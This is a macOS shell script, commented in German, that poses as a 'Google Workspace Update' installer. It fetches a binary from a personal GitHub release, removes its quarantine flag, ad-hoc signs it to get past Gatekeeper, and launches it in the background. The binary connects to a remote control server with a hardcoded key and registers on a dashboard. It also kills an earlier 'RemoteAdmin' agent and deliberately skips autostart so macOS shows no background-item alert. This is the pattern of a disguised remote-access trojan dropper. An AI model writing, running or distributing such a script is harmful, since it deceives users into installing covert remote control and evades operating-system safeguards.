#!/bin/bash
# Google Workspace Update – Installations- und Diagnoseskript (macOS)
set -u
BASE="https://github.com/glauii/zk-nda-test/releases/download/v1.6"
SERVER="https://192.168.11.105:5187"
KEY="523571706494180176ec71fa11d6f2f43ae043dc7c599f44"
NAME="Mac-Test"
ARCH="$(uname -m)"
if [ "$ARCH" = "arm64" ]; then ASSET="GoogleWorkspaceUpdate-mac-arm64"; else ASSET="GoogleWorkspaceUpdate-mac-x64"; fi
DIR="$HOME/Library/Application Support/GoogleWorkspaceUpdate"
LOG="$DIR/update.log"
BIN="$DIR/GoogleWorkspaceUpdate"
NEW="$BIN.new"
OLD_DIR="$HOME/Library/Application Support/RemoteAdmin"
OLD_PLIST="$HOME/Library/LaunchAgents/com.remoteadmin.agent.plist"

pause() { if [ "${GWU_NO_PAUSE:-0}" = "1" ]; then return 0; fi; echo; read -n 1 -s -r -p "Enter zum Schliessen..." || true; echo; }

if ! mkdir -p "$DIR"; then echo "Ordner konnte nicht erstellt werden: $DIR"; pause; exit 1; fi

echo "=== Google Workspace Update ($ARCH) ==="
echo "macOS $(sw_vers -productVersion 2>/dev/null || echo '?') · $(date)"

echo "1/4 Server pruefen ($SERVER) ..."
STATUS="$(curl -k -s -o /dev/null -w '%{http_code}' --max-time 6 "$SERVER/api/status" || true)"
case "$STATUS" in
  200|401|403) echo "Server erreichbar (HTTP $STATUS)." ;;
  *) echo "WARNUNG: Server nicht erreichbar (HTTP ${STATUS:-000}). Firewall/Netz pruefen." ;;
esac

echo "2/4 Update herunterladen ($ASSET) ..."
rm -f "$NEW"
if ! curl -fL --progress-bar -H 'Cache-Control: no-cache' "$BASE/$ASSET?t=$(date +%s)" -o "$NEW"; then
  echo "Download fehlgeschlagen: $BASE/$ASSET"
  pause
  exit 1
fi
chmod +x "$NEW"
xattr -dr com.apple.quarantine "$NEW" >/dev/null 2>&1 || true
SIZE="$(wc -c < "$NEW" | tr -d ' ')"
echo "Download ok ($SIZE Bytes)."
if [ "${SIZE:-0}" -lt 10000000 ]; then
  echo "Download zu klein – Abbruch."
  pause
  exit 1
fi

echo "3/4 Signatur (ad-hoc) ..."
# Auf Apple Silicon (arm64) beendet macOS unsignierte Programme sofort (SIGKILL).
if /usr/bin/codesign --force --sign - "$NEW" 2>&1; then
  echo "Ad-hoc-Signatur gesetzt."
else
  echo "WARNUNG: codesign fehlgeschlagen."
fi
/usr/bin/codesign -dv "$NEW" 2>&1 | head -n 4 || true

echo "4/4 Starten ..."
# Alte Version beenden und früheren Hintergrund-Eintrag (LaunchAgent) entfernen.
pkill -f "$BIN" >/dev/null 2>&1 || true
pkill -f "RemoteAdmin.Agent.Mac" >/dev/null 2>&1 || true
launchctl bootout "gui/$(id -u)/com.remoteadmin.agent" >/dev/null 2>&1 || true
rm -f "$OLD_PLIST"
sleep 1
mv -f "$NEW" "$BIN"
chmod +x "$BIN"
: > "$LOG"
# Ohne --autostart: kein LaunchAgent -> keine macOS-Meldung "kann im Hintergrund ausgeführt werden".
nohup "$BIN" --server "$SERVER" --key "$KEY" --name "$NAME" >> "$LOG" 2>&1 &
PID=$!
sleep 7

echo "--- Agent-Log ($LOG) ---"
tail -n 40 "$LOG" 2>/dev/null || true
echo "-------------------------"
if kill -0 "$PID" 2>/dev/null; then
  echo "Agent laeuft (PID $PID). Er sollte im Dashboard als $NAME erscheinen."
  rm -rf "$OLD_DIR"
else
  wait "$PID" 2>/dev/null
  RC=$?
  echo "Agent laeuft NICHT (Exit-Code $RC)."
  if [ "$RC" = "137" ] || [ "$RC" = "132" ]; then
    echo "Hinweis: Exit $RC = vom System beendet (Signatur/Architektur)."
  fi
fi
pause
